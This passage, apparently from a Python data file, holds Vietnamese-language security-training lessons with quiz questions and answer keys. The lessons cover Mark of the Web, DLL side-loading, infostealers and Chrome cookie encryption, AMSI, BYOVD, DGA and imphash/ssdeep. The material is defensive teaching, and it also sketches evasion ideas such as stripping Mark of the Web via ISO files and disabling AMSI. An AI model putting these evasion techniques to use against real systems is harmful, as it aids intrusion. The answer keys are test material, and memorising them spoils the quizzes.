       "olevba không thực thi macro, chỉ đọc mã, nên an toàn để chạy trên máy phân tích."),
      ("Macro nào của Excel tự chạy khi mở workbook?", ["Workbook_Open"],
       "Workbook_Open thuộc nhóm AutoExec. Bên Word, tên tương ứng hay gặp là AutoOpen.")]),

    ("malware", "Mark of the Web: dấu cho biết file đến từ Internet",
     "Khi bạn tải file từ trình duyệt, Windows gắn vào file một luồng dữ liệu phụ NTFS (alternate data stream) tên là `Zone.Identifier`. Dấu này gọi là Mark of the Web, và Office, SmartScreen hay chính sách chặn macro dựa vào nó để cảnh báo.\n\n"
     "Bên trong có trường ZoneId: 0 là máy tính này, 1 là mạng nội bộ, 2 là trang tin cậy, 3 là Internet, 4 là trang bị hạn chế. Trình duyệt thường ghi thêm URL nguồn, trừ khi tải ở chế độ ẩn danh. Xem bằng `Get-Content file.docx -Stream Zone.Identifier`.\n\n"
     "Vì vậy kẻ tấn công tìm cách làm mất dấu, ví dụ gói mã độc trong file ISO hay một số định dạng nén để file bên trong không mang theo Zone.Identifier. Nhiều đường kiểu này đã bị vá, nhưng chúng vẫn xuất hiện trên máy chưa cập nhật. Với điều tra, luồng này còn cho biết file được tải từ đâu.",
     [("Luồng dữ liệu phụ chứa Mark of the Web tên là gì?", ["Zone.Identifier"],
       "Zone.Identifier là ADS trên NTFS. Chép sang ổ FAT32 là mất luôn, vì FAT32 không có ADS."),
      ("ZoneId bằng mấy nghĩa là file đến từ Internet?", ["3", "ba"],
       "ZoneId=3 là vùng Internet, mức khiến Office chặn macro và SmartScreen hỏi lại.")]),

    ("malware", "DLL đặt cạnh chương trình: chiếm thứ tự tìm DLL",
     "Khi chương trình nạp một DLL mà không ghi đường dẫn đầy đủ, Windows tìm theo một thứ tự định sẵn. Sau các bước như chuyển hướng DLL, danh sách module đã nạp và danh sách KnownDLLs, nó tìm trong thư mục chứa chương trình, rồi mới tới thư mục hệ thống, thư mục Windows, thư mục hiện tại và PATH.\n\n"
     "Kẻ tấn công lợi dụng điều này bằng DLL side-loading: đặt một chương trình hợp lệ, có chữ ký, cạnh một DLL độc cùng tên với DLL nó cần. Chương trình sạch nạp DLL bẩn, và mã độc chạy dưới cái tên tin cậy.\n\n"
     "DLL nằm trong danh sách KnownDLLs, lưu ở registry `Session Manager\\KnownDLLs`, luôn được lấy từ bản của hệ thống nên không bị chiếm theo cách này. Giá trị registry `SafeDllSearchMode` mặc định đang bật; đặt bằng 0 thì thư mục hiện tại bị đẩy lên tìm sớm hơn.",
     [("Danh sách DLL hệ thống luôn được nạp từ bản của Windows tên là gì?", ["KnownDLLs", "Known DLLs"],
       "DLL trong KnownDLLs không bị tìm trong thư mục ứng dụng, nên side-loading nhắm vào các DLL không có trong danh sách."),
      ("Giá trị registry nào, khi đặt bằng 0, đẩy thư mục hiện tại lên tìm sớm hơn?", ["SafeDllSearchMode"],
       "SafeDllSearchMode bật theo mặc định. Tắt nó làm thư mục hiện tại đứng ngay sau thư mục ứng dụng.")]),

    ("malware", "Infostealer và cookie trình duyệt",
     "Infostealer là mã độc chuyên gom mật khẩu, cookie đăng nhập và ví tiền điện tử rồi gửi về cho kẻ tấn công. Cookie phiên đặc biệt giá trị vì dùng nó là vào thẳng tài khoản, khỏi qua mật khẩu lẫn MFA.\n\n"
     "Trên Windows, Chrome từng bảo vệ dữ liệu này bằng DPAPI (Data Protection API). DPAPI chặn được người dùng khác trên cùng máy, nhưng không chặn được ứng dụng chạy dưới chính tài khoản đang đăng nhập. Infostealer chạy với quyền người dùng nên giải mã được.\n\n"
     "Từ Chrome 127, Google thêm App-Bound Encryption, bắt đầu với cookie: dữ liệu mã hoá gắn với danh tính ứng dụng đã mã hoá nó, và một dịch vụ có đặc quyền kiểm tra ai đang xin giải mã. Kẻ tấn công phải leo quyền hoặc tiêm mã vào Chrome, những hành vi ồn ào hơn và dễ bị phát hiện hơn.",
     [("API Windows mà Chrome dùng trước đây để bảo vệ cookie viết tắt là gì?", ["DPAPI"],
       "DPAPI gắn khoá với người dùng, nên mọi tiến trình của người dùng đó đều giải mã được."),
      ("Cơ chế mã hoá gắn dữ liệu với danh tính ứng dụng của Chrome gọi là gì?", ["App-Bound Encryption", "app-bound", "ABE"],
       "App-Bound Encryption có từ Chrome 127, buộc infostealer phải làm việc ồn ào hơn để lấy cookie.")]),

    ("malware", "AMSI: quét mã đúng lúc nó đã lộ nguyên hình",
     "Mã độc dạng script hay được làm rối bằng nối chuỗi, Base64, XOR, nên quét file trên đĩa dễ trượt. Antimalware Scan Interface (AMSI) của Windows giải bài toán này bằng cách quét ở điểm cuối cùng.\n\n"
     "Dù script bị làm rối bao nhiêu lớp, cuối cùng nó phải đưa mã rõ cho engine thực thi. Đúng lúc đó, các trình chạy script có sẵn của Windows như PowerShell gọi API của AMSI để nhờ phần mềm diệt virus quét. Hàm cơ bản để quét một vùng nhớ là `AmsiScanBuffer`. Mã chỉ nằm trong bộ nhớ, không chạm ổ đĩa, vẫn bị quét.\n\n"
     "Với macro VBA, Office ghi lại các lời gọi API vào một bộ đệm. Khi gặp lời gọi rủi ro cao, nó dừng macro và gửi bộ đệm cho AMSI. Vì vậy kẻ tấn công thường cố vô hiệu hoá AMSI trước tiên, và các lệnh chạm tới AMSI trong log PowerShell là tín hiệu đáng báo động.",
     [("Giao diện của Windows cho phép quét script sau khi gỡ làm rối viết tắt là gì?", ["AMSI"],
       "AMSI quét nội dung lúc đưa vào engine, nên lớp làm rối không còn che được."),
      ("Hàm AMSI cơ bản để quét một vùng nhớ tên là gì?", ["AmsiScanBuffer"],
       "AmsiScanBuffer nhận một bộ đệm và trả kết quả đánh giá. Nhiều kỹ thuật bypass nhắm vào chính hàm này.")]),

    ("malware", "BYOVD: mang theo driver có lỗi để vào nhân",
     "Muốn tắt phần mềm bảo mật, kẻ tấn công cần chạy mã trong nhân Windows, nhưng Windows chỉ nạp driver có chữ ký. Cách lách: mang theo một driver hợp lệ, có chữ ký thật, nhưng chứa lỗ hổng đã biết, rồi khai thác lỗ hổng đó để chạy mã trong nhân. ATT&CK gọi đây là Bring Your Own Vulnerable Driver, viết tắt BYOVD, nằm trong T1068.\n\n"
     "Microsoft đáp lại bằng danh sách chặn driver có lỗ hổng (vulnerable driver blocklist), gồm driver có lỗ hổng đã biết, driver độc và chứng chỉ từng dùng ký mã độc. Từ bản cập nhật Windows 11 2022, danh sách này bật mặc định trên mọi máy và bật tắt được trong ứng dụng Windows Security.\n\n"
     "Danh sách cũng được thực thi khi bật memory integrity, tức HVCI (hypervisor-protected code integrity), Smart App Control hoặc chế độ S. Nhìn từ SOC, một service driver mới được cài ngay trước khi phần mềm EDR ngừng chạy là chuỗi cần điều tra ngay.",
     [("Kỹ thuật mang theo driver hợp lệ có lỗi để vào nhân viết tắt là gì?", ["BYOVD"],
       "BYOVD lợi dụng chữ ký thật của driver. Chặn theo danh sách driver có lỗi hiệu quả hơn chặn theo chữ ký."),
      ("Tính năng memory integrity còn được gọi bằng tên viết tắt nào?", ["HVCI"],
       "HVCI là hypervisor-protected code integrity. Bật nó thì danh sách chặn driver có lỗi cũng được thực thi.")]),

    ("malware", "DGA: tên miền điều khiển sinh ra theo ngày",
     "Nếu mã độc ghi cứng một tên miền điều khiển, người phòng thủ chỉ cần chặn tên đó. Vì vậy nhiều họ mã độc dùng Domain Generation Algorithm (DGA), mã ATT&CK T1568.002: một thuật toán sinh ra hàng loạt tên miền, thường đổi theo giờ, ngày hay tháng, đôi khi kèm một giá trị seed. Kẻ tấn công chỉ cần đăng ký một vài tên trong số đó.\n\n"
     "Mã độc sẽ thử lần lượt nhiều tên, nên phần lớn truy vấn DNS nhận về NXDOMAIN, tức tên miền không tồn tại. Một máy trạm có tỉ lệ NXDOMAIN cao bất thường, truy vấn toàn tên trông như chuỗi ngẫu nhiên, từ một tiến trình không phải trình duyệt, là dấu hiệu rõ.\n\n"
     "Phía phòng thủ có thể dịch ngược thuật toán để đoán trước tên miền, nhưng tốn công. Cách rẻ hơn là dùng DNS sinkhole: trỏ các tên đáng ngờ về một địa chỉ do mình kiểm soát để cắt liên lạc và lộ ra máy nhiễm.",
     [("Mã phản hồi DNS nào xuất hiện dày đặc khi mã độc dùng DGA?", ["NXDOMAIN"],
       "NXDOMAIN nghĩa là tên miền không tồn tại. Mã độc thử nhiều tên chưa đăng ký nên sinh ra rất nhiều NXDOMAIN."),
      ("Cách trỏ tên miền độc về địa chỉ do mình kiểm soát gọi là gì?", ["sinkhole", "DNS sinkhole"],
       "Sinkhole cắt liên lạc với máy chủ điều khiển, đồng thời cho bạn danh sách máy đang cố gọi về.")]),

    ("malware", "imphash và ssdeep: tìm họ hàng của một mẫu mã độc",
     "Hash thường như SHA-256 đổi hoàn toàn khi file đổi một byte, nên không giúp tìm các biến thể. Hai loại hash khác được dùng cho việc đó.\n\n"
     "imphash do Mandiant đề xuất, là MD5 của danh sách hàm mà file PE nhập vào, theo đúng thứ tự xuất hiện, với tên DLL và tên hàm viết thường. Thứ tự này do trình liên kết quyết định theo mã nguồn, nên hai file cùng imphash rất có thể được biên dịch từ cùng mã nguồn theo cùng cách. Nhưng file bị pack, ít hàm nhập, thì imphash kém đặc trưng.\n\n"
     "ssdeep tính context triggered piecewise hash, còn gọi là fuzzy hash. Nó so được hai file gần giống nhau dù có đoạn khác biệt. VirusTotal hiển thị cả imphash lẫn ssdeep, nên từ một mẫu bạn tìm ra được cả họ của nó.",
     [("Hash của danh sách hàm nhập trong file PE gọi là gì?", ["imphash", "import hash"],
       "imphash là MD5 của danh sách import đã chuẩn hoá. Trùng imphash gợi ý cùng nguồn, nhưng cũng có thể chỉ là cùng bộ dựng mã độc."),
      ("Công cụ fuzzy hash dùng context triggered piecewise hashing tên là gì?", ["ssdeep"],
       "ssdeep tìm file gần giống nhau, bổ sung cho imphash vốn chỉ nhìn bảng import.")]),
]
